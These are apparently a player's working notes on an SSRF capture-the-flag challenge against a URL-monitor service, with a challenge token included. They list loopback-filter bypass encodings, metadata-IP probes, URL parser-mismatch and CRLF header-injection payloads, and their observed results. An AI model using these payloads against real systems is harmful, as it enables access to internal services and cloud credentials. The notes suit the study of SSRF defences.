# Nimbus Vendor Monitor Notes

## Challenge

- Gateway:
  `gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=eyJleHAiOjE3NzU4Nzk1MjksInJvdXRlIjoidGVhbS0xMC0xOS1uaW1idXMtdmVuZG9yLW1vbml0b3ItMTc3NTg3NzcyMCJ9.N0YTESb5Y6kQvHsqR6N0ZCxACe7kd24aOoRuvrujL0o`

## Recon

- Available endpoints from challenge statement / app:
  - `GET /`
  - `GET /monitor/check?url=<absolute-http-url>`
  - `GET /monitor/raw?url=<absolute-http-url>`
  - `GET /internal/admin`

- `/internal/admin` from outside returns:
  - `403 internal endpoint: local requests only`

- `/monitor/check?url=http://example.com`
  - Works
  - Returns HTML wrapper with upstream status/content

- `/monitor/raw?url=http://example.com`
  - Works
  - Returns raw text with:
    - `target=...`
    - `status=...`
    - upstream body

## Validation / Policy Behavior

- Only absolute `http(s)` URLs are accepted
  - `file://`, `gopher://`, `ftp://` all return `400`

- Local policy blocks obvious loopback forms:
  - `127.0.0.1`
  - `localhost`
  - `0.0.0.0`
  - `::1`
  - `127.0.0.1.nip.io`
  - `localhost.localdomain`

- Non-canonical loopback forms bypass validation but fetch fails:
  - `127.1`
  - `2130706433`
  - `0177.0.0.1`
  - `0x7f000001`
  - `localtest.me`
  - `lvh.me`
  - Result is usually `502 ConnectionError`

- Private IP ranges are not blocked at validation time:
  - `10.43.0.1`
  - `169.254.169.254`
  - Both timed out / `502 ConnectTimeout`

## Redirect Behavior

- `https://httpbin.org/redirect-to?url=http://127.1/internal/admin`
  - checker status `302`
  - appears not to follow redirect

- `https://httpbin.org/absolute-redirect/1`
  - checker status `302`
  - still shows redirect response

## Gateway SSRF Findings

- Requesting the public gateway through checker works:
  - `http://gateway.sanchoi.iahn.hanoi.vn:30038/?fctftoken=<token>`
  - checker sees `302`

- Requesting admin through public gateway:
  - `http://gateway.sanchoi.iahn.hanoi.vn:30038/internal/admin?fctftoken=<token>`
  - checker sees `302`
  - body is `Found` redirect to `/internal/admin`

- Requesting admin without token through checker:
  - `http://gateway.sanchoi.iahn.hanoi.vn:30038/internal/admin`
  - checker sees `401 missing token`

## Cookie Findings

- Hypothesis tested:
  use gateway once to set `FCTF_Auth_Token`, then use checker to fetch `/internal/admin`

- Result:
  checker does **not** persist cookie jar between fetches

- Sequence tested:
  1. checker fetches `http://gateway.../?fctftoken=<token>`
  2. checker fetches `http://gateway.../internal/admin`
  3. still gets `401 missing token`

- Also tested:
  send outer request with header `Cookie: FCTF_Auth_Token=<token>`

- Result:
  checker does **not** forward outer cookies to upstream fetch

## Parser / URL Mismatch Findings

- Interesting mismatch:
  - `http://127.1@gateway.sanchoi.iahn.hanoi.vn:30038/internal/admin?fctftoken=<token>`
  - checker reaches public gateway and gets `302`

- Interesting mismatch:
  - `http://127.1%23@example.com/internal/admin`
  - checker ends up hitting `example.com`

- Backslash quirks:
  - `http://gateway.sanchoi.iahn.hanoi.vn\\@127.1/internal/admin`
  - returns upstream `404 nginx`

- Some malformed hosts trigger app error:
  - `http://127.1..../internal/admin`
  - `http://127.1%2e%2e/internal/admin`
  - outer response becomes `500 Internal Server Error`

## Header Injection Attempts

- Tried CRLF in path / authority to inject:
  - `Cookie: FCTF_Auth_Token=...`
  - `X-Forwarded-For: 127.0.0.1`

- Results:
  - no successful privilege bypass found
  - some payloads still return `401 missing token`
  - some are blocked as destination not allowed
  - some produce `InvalidURL` / `ConnectionError`

## Current Best Understanding

- This challenge is very likely SSRF / parser mismatch related
- `/monitor/check` and `/monitor/raw` can both fetch external URLs
- There is a local-only admin area at `/internal/admin`
- Validator and actual fetcher do not parse URLs exactly the same way
- Cookie-based auth exists via `FCTF_Auth_Token`, but checker does not seem to reuse or forward cookies
- Most promising remaining paths:
  - exploit malformed URL handling that causes `500`
  - find a parser mismatch that reaches local/internal target in a single request
  - find a hostname/service/IP inside cluster that is reachable and treated as local by target app

## Useful Payloads Already Tested

```text
http://127.0.0.1/internal/admin
http://localhost/internal/admin
http://127.1/internal/admin
http://2130706433/internal/admin
http://0x7f000001/internal/admin
https://httpbin.org/redirect-to?url=http://127.1/internal/admin
http://gateway.sanchoi.iahn.hanoi.vn:30038/internal/admin?fctftoken=<token>
http://127.1@gateway.sanchoi.iahn.hanoi.vn:30038/internal/admin?fctftoken=<token>
http://127.1%23@example.com/internal/admin
http://127.1..../internal/admin
http://127.1%2e%2e/internal/admin
```
